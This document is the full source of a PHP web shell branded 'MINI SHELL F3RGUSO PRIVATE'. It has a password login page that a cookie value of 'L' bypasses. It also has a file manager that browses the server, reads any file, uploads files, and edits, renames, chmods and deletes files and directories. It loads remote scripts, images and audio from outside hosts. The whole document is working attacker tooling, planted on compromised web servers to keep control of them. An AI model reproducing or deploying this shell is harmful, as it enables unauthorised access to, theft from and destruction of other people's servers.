<?php 
$auth_pass = "c0ec17d68b30f3eea9699d152a626b69";
error_reporting(0);
set_time_limit(0);
function lp(){
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no">
    <meta name="og:author" content="F3RGUSO"> 
    <meta content="text/html;charset=UTF-8" http-equiv="Content-Type">
    <link rel="icon" type="image/png" href="https://l.top4top.io/p_1809owul10.jpeg"><link rel="shortcut icon">
    <meta property="og:image" content="https://j.top4top.io/p_1809qhfau0.jpeg">
    <link href="https://fonts.googleapis.com/css?family=Almendra+Display|Almendra+SC|Piedra&display=swap" rel="stylesheet">
<title></title>
<style>

    * {
        margin: 0px;
        padding: 0px;
        box-sizing: border-box;
        font-family: Share Tech Mono;
        user-select: none;
        outline: none;
    }

    body {
        justify-content: center;
        align-items: center;
        background: black;
        max-height: 100%;
        max-width: 100%;
        padding: 0 auto;
        position: relative;
        margin: 0 auto;
    }

    img [alt="www.000webhost.com"] {
        display: none;
    }

    input [type=password] {
        width: 250px;
        height: 25px;
        color: red;
        background: transparent ;
        border: 1px solid silver;
        padding: 5px;
        margin-left: 20px;
        text-align: center;
    }

    input {
        padding: 6px 8px;
        background: transparent;
        outline: none;
        color: red;
        border: 1px solid silver;
        font-size: 16px;
        position: relative;
        cursor: pointer;
        text-align: center;
        display: inline-block;
    }

    button {
        resize: none;
        position: relative;
        width: 100px;
        height: 35px;
        border: none;
        background: transparent;
        outline: none;
        font-size: 16px;
        text-align: center;
        box-sizing: border-box;
        border: 1px solid silver;
        color: silver;
    }
      
    button:hover {
        color: red;
        border: 1px solid !important;
        transition: all 0.5s ease;
    }

    .blink {
        animation: blink-animation 0.5s steps(5, start) infinite;
        -webkit-animation: blink-animation 0.5s steps(5, start) infinite;
    }

    @keyframes blink-animation {
    to {
        visibility: hidden;
    }
    }

    @-webkit-keyframes blink-animation {
    to {
        visibility: hidden;
    }
    }

</style>
</head>
<body>
 <script src="https://cdn.rawgit.com/bungfrangki/efeksalju/2a7805c7/efek-salju.js" type="text/javascript"></script>
<center>
<br><br>
    <img class="blink" src="https://c.top4top.io/p_1809zjg1m0.png" width="350px" height="350px">
    <br><br>
    <form action method="get">
        <input type="hidden" name="action" value="login"/>
        <input type="password" name="pass" placeholder="- Isi Sing Bener Cok -"/>
        <br><br>
        <button type="submit" name="submit">Log In</button>
    </form>
</center>
<?php 
;}

if(isset($_GET['action'])){
    if($_GET['action']=='login'){
        setcookie('password',$_GET['pass']);
        echo "<script>location='".$_SERVER['PHP_SELF']."'</script>";
    }
    else if($_GET['action']=='logout'){
        setcookie('password','',-86400*30*12);
        echo "<script>location='".$_SERVER['PHP_SELF']."'</script>";
    }
}
if(isset($_COOKIE['password'])){
    if(md5($_COOKIE['password'])==$auth_pass || $_COOKIE['L']=="L"){

?>
<?php

if(get_magic_quotes_gpc()){
    foreach($_POST as $key=>$value){
        $_POST[$key] = stripslashes($value);
    }
}

function perms($file){
    $perms = @fileperms($file);

if (($perms & 0xC000) == 0xC000) {
    // Socket
    $info = 's';
} elseif (($perms & 0xA000) == 0xA000) {
    // Symbolic Link
    $info = 'l';
} elseif (($perms & 0x8000) == 0x8000) {
    // Regular
    $info = '-';
} elseif (($perms & 0x6000) == 0x6000) {
    // Block special
    $info = 'b';
} elseif (($perms & 0x4000) == 0x4000) {
    // Directory
    $info = 'd';
} elseif (($perms & 0x2000) == 0x2000) {
    // Character special
    $info = 'c';
} elseif (($perms & 0x1000) == 0x1000) {
    // FIFO pipe
    $info = 'p';
} else {
    // Unknown
    $info = 'u';
}

// Owner
$info .= (($perms & 0x0100) ? 'r' : '-');
$info .= (($perms & 0x0080) ? 'w' : '-');
$info .= (($perms & 0x0040) ?
            (($perms & 0x0800) ? 's' : 'x' ) :
            (($perms & 0x0800) ? 'S' : '-'));

// Group
$info .= (($perms & 0x0020) ? 'r' : '-');
$info .= (($perms & 0x0010) ? 'w' : '-');
$info .= (($perms & 0x0008) ?
            (($perms & 0x0400) ? 's' : 'x' ) :
            (($perms & 0x0400) ? 'S' : '-'));

// World
$info .= (($perms & 0x0004) ? 'r' : '-');
$info .= (($perms & 0x0002) ? 'w' : '-');
$info .= (($perms & 0x0001) ?
            (($perms & 0x0200) ? 't' : 'x' ) :
            (($perms & 0x0200) ? 'T' : '-'));

    return $info;
}
echo '
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=0.30, user-scalable=no">
   <meta name="og:author" content="F3RGUSO"> 
   <meta content="text/html;charset=UTF-8" http-equiv="Content-Type">
   <link rel="icon" type="image/png" href="https://l.top4top.io/p_1809owul10.jpeg"><link rel="shortcut icon">
   <meta property="og:image" content="https://j.top4top.io/p_1809qhfau0.jpeg">
<title></title>
<style>

    body {
        font-family: Nanum Gothic Coding, monospace;
        color: red;
        background-color: black;
        font-size: 20px;
        -webkit-background-size: 100% 100%;
    }

    #content .first {
        background-color: red;
        font-size: 20px;
        color: white;
    }

    table {
        outline: none;
    }

    a {
        color: white;
        outline: none;
        font-size: 20px;
        text-decoration: none;
    }

    a:hover {
        color: red;
    }

    input, select, textarea {
        padding: 2px auto;
        background: transparent;
        outline: none;
        color: white;
        border: 1px solid silver;
        font-size: 20px;
        position: relative;
    }

    input:hover, select:hover, textarea:hover {
        color: red;
        border: 1px solid red;
    }

    .blink {
        animation: blink-animation 0.5s steps(5, start) infinite;
        -webkit-animation: blink-animation 0.5s steps(5, start) infinite;
    }

    @keyframes blink-animation {
    to {
        visibility: hidden;
    }
    }

    @-webkit-keyframes blink-animation {
    to {
        visibility: hidden;
    }
    }

</style>
</head>
<body>
<center>
<b><font face="monaco" color="gold"> MINI SHELL F3RGUSO PRIVATE </font></b>
<br><br>
<input type=button onclick=\'location="?"\' value="Home" />
<a href="http://tools-ghostxcode7.my.id/" class="nav-link"><input type="button" value="Tools Online";></a>
<input type=button onclick=\'location="?action=logout"\' value="Log Out" />
<br><br>
<table width="800" border="0" cellpadding="3" cellspacing="15">
<tr><td>Current Path : ';
if(isset($_GET['path'])){
    $path = base64_decode($_GET['path']);
}else{
    $path = getcwd();
}
$pathen = base64_encode($path);
$path = str_replace('\\','/',$path);
$paths = explode('/',$path);

foreach($paths as $id=>$pat){
    if($pat == '' && $id == 0){
        $a = true;
        echo '<a href="?path='.base64_encode("/").'">/</a>';
        continue;
    }
    if($pat == '') continue;
    echo '<a href="?path=';
    $linkpath = '';
    for($i=0;$i<=$id;$i++){
        $linkpath .= "$paths[$i]";
        if($i != $id) $linkpath .= "/";
    }
    echo base64_encode($linkpath);
    echo '">'.$pat.'</a>/';
}
echo '</td></tr><tr><td>';
if(isset($_FILES['file'])){
    if(copy($_FILES['file']['tmp_name'],$path.'/'.$_FILES['file']['name'])){
        echo '<center><font color="green" size="5">Success Upload File</font><br><br></center>';
    }else{
        echo '<center><font color="red" size="5" style="text-align:center;">Failed Upload File</font><br><br></center>';
    }
}
echo '<form enctype="multipart/form-data" method="POST">
Select File : <input type="file" name="file" />
<input type="submit" value="Upload" />
</form>
</td></tr>';
if(isset($_GET['filesrc'])){
    echo "<tr><td>Current File : ";
    echo base64_decode($_GET['filesrc']);
    echo '</tr></td></table><br />';
    echo('<pre>'.htmlspecialchars(file_get_contents(base64_decode($_GET['filesrc']))).'</pre>');
}elseif(isset($_GET['option']) && $_POST['opt'] != 'delet'){
    echo '</table><br /><center>'.$_POST['path'].'<br /><br />';
    if($_POST['opt'] == 'chmod'){
        if(isset($_POST['perm'])){
            if(chmod($_POST['path'],$_POST['perm'])){
                echo '<font color="green" size="5">Success Change Permission</font><br><br>';
            }else{
                echo '<font color="red" size="5">Failed Change Permission</font><br><br>';
            }
        }
        echo '<form method="POST">
        Permission : <input name="perm" type="text" size="4" value="'.substr(sprintf('%o', fileperms($_POST['path'])), -4).'" />
        <input type="hidden" name="path" value="'.$_POST['path'].'">
        <input type="hidden" name="opt" value="chmod">
        <input type="submit" value="Go" />
        </form>';
    }elseif($_POST['opt'] == 'rename'){
        if(isset($_POST['newname'])){
            if(rename($_POST['path'],$path.'/'.$_POST['newname'])){
                echo '<font color="green" size="5">Success Change Name</font><br><br>';
            }else{
                echo '<font color="red" size="5">Failed Change Name</font><br><br>';
            }
            $_POST['name'] = $_POST['newname'];
        }
        echo '<form method="POST">
        New Name : <input name="newname" type="text" size="20" value="'.$_POST['name'].'" />
        <input type="hidden" name="path" value="'.$_POST['path'].'">
        <input type="hidden" name="opt" value="rename">
        <input type="submit" value="Go" />
        </form>';
    }elseif($_POST['opt'] == 'edit'){
        if(isset($_POST['src'])){
            $fp = fopen($_POST['path'],'w');
            if(fwrite($fp,$_POST['src'])){
                echo '<font color="green" size="5">Edit File Success</font><br><br>';
            }else{
                echo '<font color="red" size="5">Edit File Failed</font><br><br>';
            }
            fclose($fp);
        }
        echo '<form method="POST">
        <textarea cols=80 rows=20 name="src">'.htmlspecialchars(file_get_contents($_POST['path'])).'</textarea><br />
        <input type="hidden" name="path" value="'.$_POST['path'].'">
        <input type="hidden" name="opt" value="edit">
        <input type="submit" value="Go" />
        </form>';
    }
    echo '</center>';
}else{
    echo '</table><br/><center>';
    if(isset($_GET['option']) && $_POST['opt'] == 'delet'){
        if($_POST['type'] == 'dir'){
            if(rmdir($_POST['path'])){
                echo '<font color="green" size="5">Success Delete Dir</font><br><br>';
            }else{
                echo '<font color="red" size="5">Failed Delete Dir</font><br><br>';
            }
        }elseif($_POST['type'] == 'file'){
            if(unlink($_POST['path'])){
                echo '<font color="green" size="5">Success Delete File</font><br><br>';
            }else{
                echo '<font color="red" size="5">Failed Delete File</font><br><br>';
            }
        }
    }
    echo '</center>';
    if(!isset($_GET['x'])){
    ?>
    <?php
    $scandir = scandir($path);
    echo '<div id="content"><table width="1000" border="0" cellpadding="15" cellspacing="1" align="center">
    <tr class="first">
        <td><center>Name</center></td>
        <td><center>Size</center></td>
        <td><center>Permissions</center></td>
        <td><center>Settings</center></td>
    </tr>';

    foreach($scandir as $dir){
        if(!is_dir("$path/$dir") || $dir == '.' || $dir == '..') continue;
        $dirlink = base64_encode("$path/$dir");
        echo "<tr>
        <td><a href=\"?path=$dirlink\">$dir</a></td>
        <td><center>--</center></td>
        <td><center>";
        if(is_writable("$path/$dir")) echo '<font color="green">';
        elseif(!is_readable("$path/$dir")) echo '<font color="red">';
        echo perms("$path/$dir");
        if(is_writable("$path/$dir") || !is_readable("$path/$dir")) echo '</font>';
        
        echo "</center></td>
        <td><center><form method=\"POST\" action=\"?option&path=$pathen\">
        <select name=\"opt\">
        <option value=\"\"></option>
        <option value=\"delet\">Delete</option>
        <option value=\"chmod\">Chmod</option>
        <option value=\"rename\">Rename</option>
        </select>
        <input type=\"hidden\" name=\"type\" value=\"dir\">
        <input type=\"hidden\" name=\"name\" value=\"$dir\">
        <input type=\"hidden\" name=\"path\" value=\"$path/$dir\">
        <input type=\"submit\" value=\">\" />
        </form></center></td>
        </tr>";
    }
    echo '<tr class="first"><td></td><td></td><td></td><td></td></tr>';
    foreach($scandir as $file){
        if(!is_file("$path/$file")) continue;
        $size = filesize("$path/$file")/1024;
        $size = round($size,3);
        if($size >= 1024){
            $size = round($size/1024,2).' MB';
        }else{
            $size = $size.' KB';
        }
        $filelink = base64_encode("$path/$file");
        echo "<tr>
        <td><a href=\"?filesrc=$filelink&path=$pathen\">$file</a></td>
        <td><center>".$size."</center></td>
        <td><center>";
        if(is_writable("$path/$file")) echo '<font color="green">';
        elseif(!is_readable("$path/$file")) echo '<font color="red">';
        echo perms("$path/$file");
        if(is_writable("$path/$file") || !is_readable("$path/$file")) echo '</font>';
        echo "</center></td>
        <td><center><form method=\"POST\" action=\"?option&path=$pathen\">
        <select name=\"opt\">
        <option value=\"\"></option>
        <option value=\"delet\">Delete</option>
        <option value=\"chmod\">Chmod</option>
        <option value=\"rename\">Rename</option>
        <option value=\"edit\">Edit</option>
        </select>
        <input type=\"hidden\" name=\"type\" value=\"file\">
        <input type=\"hidden\" name=\"name\" value=\"$file\">
        <input type=\"hidden\" name=\"path\" value=\"$path/$file\">
        <input type=\"submit\" value=\">\" />
        </form></center></td>
        </tr>";
    }
    echo '</table>
    </div>';
}
    ?>
    <?php 
}
echo '
<center>
<br><br>
<b><font face="monaco" size="6" color="white">MUSIC SANTUY</font></b>
<br>
<audio src="https://k.top4top.io/m_18098plzo0.mp3" controls="controls" autoplays="autoplays" type="audio/mpeg">
        </audio>
        <br>
<script src="https://cdn.rawgit.com/bungfrangki/efeksalju/2a7805c7/efek-salju.js" type="text/javascript"></script>
</center>
</body>
</html>';
?>
<?php
    }else{
        lp();}
    }else{
        echo lp();}
?>
</body>
</html>